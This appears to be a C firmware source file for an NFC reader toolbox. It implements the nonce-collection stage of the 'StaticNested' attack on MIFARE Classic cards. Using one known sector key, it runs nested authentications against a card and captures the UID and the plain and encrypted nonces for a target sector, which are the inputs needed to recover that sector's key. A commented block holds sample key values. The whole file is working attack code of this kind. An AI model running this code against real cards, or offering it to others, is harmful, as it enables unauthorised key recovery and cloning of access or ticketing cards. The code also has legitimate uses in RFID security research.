#include "X_mf1_toolbox.h"
#include "X_Mifare.h"
#include "X_Crapto1.h"
#include "X_Crypto1.h"

#include "X_mf1_staticnested.h"

#include "libNFC/X_Core0.h"
#include "libNFC/Comm/X_Comm.h"
#include "libNFC/ISO14A/X_14443A_HW.h"
#include "2-NFC/ISO14A/X_ISO14A_App.h"

extern uint8_t Halt_Func(uint8_t is_encry, struct Crypto1State *pcs);
extern uint64_t bytes_to_num(uint8_t *src, uint32_t len);
extern void num_to_bytes(uint64_t n, size_t len, uint8_t* dest);

#ifdef Attack_StaticNested_EN

//input para:
//keyKnown -- 8
//blkKnown -- 1
//typKnown -- 1
//targetBlock -- 1
//targetType -- 1
//output para:
//uid(4) + targetType(1) + nt0(4) + nr0(4) + nt1(4) + nr1(4)

/**
* @brief    : StaticNested core, used to collect NT.
*               This function is only responsible for collection and is not responsible for converting and parsing to KS.
* @param    :p_nt1       : NT1, non encrypted.
* @param    :p_nt2       : NT2, encrypted.
* @param    :keyKnown    : U64 value of the known key of the card
* @param    :blkKnown    : The sector to which the card's known secret key belongs
* @param    :typKnown    : The known key type of the card, 0x60 (A key) or 0x61 (B key)
* @param    :targetBlock : Target sectors that require nested attacks
* @param    :targetType  : Target key types that require nested attacks
* @param    :nestedAgain : StaticNested enhanced vulnerability, which can obtain two sets of encrypted random numbers based on nested verification of known keys
* @retval   : Successfully collected and returned to STATUS_HF_TAG_OK, otherwise an error code will be returned.
*
*/
uint8_t staticnested_recover_core(uint32_t *p_uid, uint32_t *p_nt1, uint32_t *p_nt2, uint64_t keyKnown, uint8_t blkKnown, uint8_t typKnown, uint8_t targetBlock, uint8_t targetType, uint8_t nestedAgain) {
    struct Crypto1State mpcs = {0, 0};
    struct Crypto1State *pcs = &mpcs;
    uint8_t len, res;
    uint8_t parity[4] = {0x00};
    uint8_t answer[4] = {0x00};
    static uint32_t uid, nt1, nt2;

    static uint8_t status;

    status = nestedAgain;
    printf("nestedAgain0: %d\n", status);

    //printf("UID: %08X\n", uid);
    Halt_Func(0, NULL);
    printf("Halt tag at first ...\n");

    //1.WUPA/REQA
    uint16_t resp = X_RF14443A_Reqa();//success return ATQA
    if(resp == 0xFFFF){
        return 1;
    }

    //3.SEL UID -- Quick select
    res = X_RF14443A_SelCL1(mf1_attack_core.u8Mf1ToolBoxUidArray);//success return SAK
    if(res == 0xFF){
        return 3;
    }
    uid = bytes_to_num(mf1_attack_core.u8Mf1ToolBoxUidArray, 4);
    printf("UID: %08X\n", uid);

    //get nt1, AUTH_FIRST=0
	res = authex(pcs, uid, blkKnown, typKnown, keyKnown, AUTH_FIRST, &nt1);
    if (res != 0) {
        printf("static_nested_recover_core err4\n");
        return 4;
    }
    printf("get nt1: %08X\n", nt1);

	//AUTH_NESTED=2
	printf("nestedAgain1: %d\n", status);
    if (nestedAgain) {
        printf("nestedAgain ...\n");
        res = authex(pcs, uid, blkKnown, typKnown, keyKnown, AUTH_NESTED, NULL);
        if (res != 0) {
            printf("static_nested_recover_core err5\n");
            return 5;
        }
    }
    // Then there is nested verification
    len = send_cmd(pcs, AUTH_NESTED, targetType, targetBlock, &status, answer, parity, U8ARR_BIT_LEN(answer));
    if (len != 4) {
        printf("static_nested_recover_core err6, len= %d\n", len);
        return 6;
    }

    nt2 = bytes_to_num(answer, 4);

    *p_uid = (uint32_t)uid;
    *p_nt1 = (uint32_t)nt1;
    *p_nt2 = (uint32_t)nt2;

    if (nestedAgain)
    {
        printf("1- nt1 nt2 %u %u\n", nt1, nt2);
        printf("1- nt1 nt2 %08X %08X\n", nt1, nt2);
    }
    else
    {
        printf("UID: %u\n", uid);
        printf("0- nt1 nt2 %u %u\n", nt1, nt2);
        printf("0- nt1 nt2 %08X %08X\n", nt1, nt2);
    }

    return 0;
}

/**
* @brief    : StaticNested encapsulates and calls the functions implemented by the core to collect 2 sets of random numbers.
*               This function is only responsible for collection and is not responsible for converting and parsing to KS.
* @param    :keyKnown    : U64 value of the known key of the card
* @param    :blkKnown    : The sector to which the card's known secret key belongs
* @param    :typKnown    : The known key type of the card, 0x60 (A key) or 0x61 (B key)
* @param    :targetBlock : Target sectors that require nested attacks
* @param    :targetType  : Target key type that require nested attacks
* @param    :sncs        : StaticNested Decrypting Core Structure Array
* @retval   : Successfully collected and returned to STATUS_HF_TAG_OK, otherwise an error code will be returned.
*
*/
uint8_t staticnested_recover_key(uint64_t keyKnown, uint8_t blkKnown, uint8_t typKnown, uint8_t targetBlock, uint8_t targetType, mf1_staticnested_core_t *sncs) 
{
    uint8_t res;

    res = X_RF14443A_GetUid(mf1_attack_core.u8Mf1ToolBoxUidArray);
    if (res != 0) {
        return res;
    }
    if (mf1_attack_core.u8Mf1ToolBoxUidArray[0] == 0x88)  //7B
    {
        return 0xFF;
    }

    res = staticnested_recover_core(&sncs->uid, &sncs->nt0, &sncs->nr0, keyKnown, blkKnown, typKnown, targetBlock, targetType, false);
    if (res != 0) {
        return res;
    }
    res = staticnested_recover_core(&sncs->uid, &sncs->nt1, &sncs->nr1, keyKnown, blkKnown, typKnown, targetBlock, targetType, true);
    if (res != 0) {
        return res;
    }

    return 0;
}

mf1_staticnested_core_t staticnested_core;

uint8_t X_staticnested_demo()
{
    printf("X_staticnested_demo\n");

    uint8_t res = 0;

    uint64_t SNkeyKnown;
    uint32_t SNuid;
    uint8_t SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType;
    //mf1_static_nested_core_t SN_static_nested_core_t;

    SNkeyKnown = mf1_attack_core.keyKnown;
    SNblkKnown = mf1_attack_core.blkKnown;
    SNtypKnown = mf1_attack_core.typKnown;
    SNtargetBlock = mf1_attack_core.targetBlock;
    SNtargetType = mf1_attack_core.targetType;
    
    /*
    //fudan micro
    SNkeyKnown = 0xA396EFA4E24FULL;//0x518B3354E760ULL;//0xA31667A8CEC1ULL;//0x0000FFFFFFFFFFFF;
    SNblkKnown = 0x00;
    SNtypKnown = 0x64;
    SNtargetBlock = 0x08;
    SNtargetType = 0x60;
    */
    RF14443A_Carrier_On_Delay(1000); //2.36ms   //32/fc
    X_PIOCapture1Init();

    if (0 == staticnested_recover_key(SNkeyKnown, SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType, &staticnested_core))
    //if (0 == staticnested_recover_key(attack_core->keyKnown, attack_core->blkKnown, attack_core->typKnown, attack_core->targetBlock, attack_core->targetType, &staticnested_core))
    {
        printf("staticnested ok..\n");

        printf("staticnested uid: %08X \n", staticnested_core.uid);

        printf("staticnested nt0: %08X \n", staticnested_core.nt0);
        printf("staticnested nr0: %08X \n", staticnested_core.nr0);
       
        printf("staticnested nt1: %08X \n", staticnested_core.nt1);
        printf("staticnested nr1: %08X \n", staticnested_core.nr1);
    
        if (staticnested_core.nt0 == staticnested_core.nt1)
        {
            res = 0;
        }
        else 
        {
            printf("staticnested nt0!=nt1..\n");
            res = 2;
        }
    }
    else
    {
        printf("staticnested err..\n");
        res = 1;
    }

    X_PIOCapture1Deinit();
    X_NFCFiledOff();

    return res;
}

#endif
